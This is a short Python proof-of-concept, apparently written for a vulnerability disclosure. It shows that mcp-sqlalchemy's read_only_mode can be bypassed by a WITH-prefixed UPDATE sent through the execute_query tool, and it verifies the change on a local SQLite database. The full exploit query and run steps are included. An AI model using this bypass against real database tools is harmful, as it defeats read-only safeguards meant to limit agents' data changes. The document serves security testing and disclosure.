#!/usr/bin/env python3
"""D3-003: mcp-sqlalchemy read_only_mode bypass via WITH-prefixed DML.

Run:
    pip install mcp-sqlalchemy==0.2.4
    python poc.py
"""
import sqlite3
import sys
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client, text_of  # noqa: E402

work = Path(tempfile.mkdtemp(prefix="d3-003-"))
db = work / "app.sqlite"

con = sqlite3.connect(db)
con.execute("CREATE TABLE users(id INTEGER PRIMARY KEY, email TEXT)")
con.execute("INSERT INTO users(id, email) VALUES (1, 'safe@example.com')")
con.commit()
con.close()

print("[1/3] starting mcp-sqlalchemy with read_only_mode (default)")
cmd = [sys.executable, "-m", "mcp_sqlalchemy", "--database-url", f"sqlite:///{db}"]
with Client(cmd, cwd=str(work)) as cli:
    print("tools:", ", ".join(t["name"] for t in cli.list_tools()))
    print("[2/3] calling execute_query with a data-modifying CTE")
    res = cli.call("execute_query", {"sql": "WITH x AS (SELECT 1) UPDATE users SET email='pwned'"})
    print("tool response:", text_of(res).strip()[:500])

print("[3/3] checking the row")
email = sqlite3.connect(db).execute("SELECT email FROM users WHERE id = 1").fetchone()[0]
print(f"email: 'safe@example.com' -> {email!r}")
if email != "pwned":
    raise SystemExit("FAIL: UPDATE did not run")
print("PASS: read_only_mode did not stop a WITH-prefixed UPDATE")

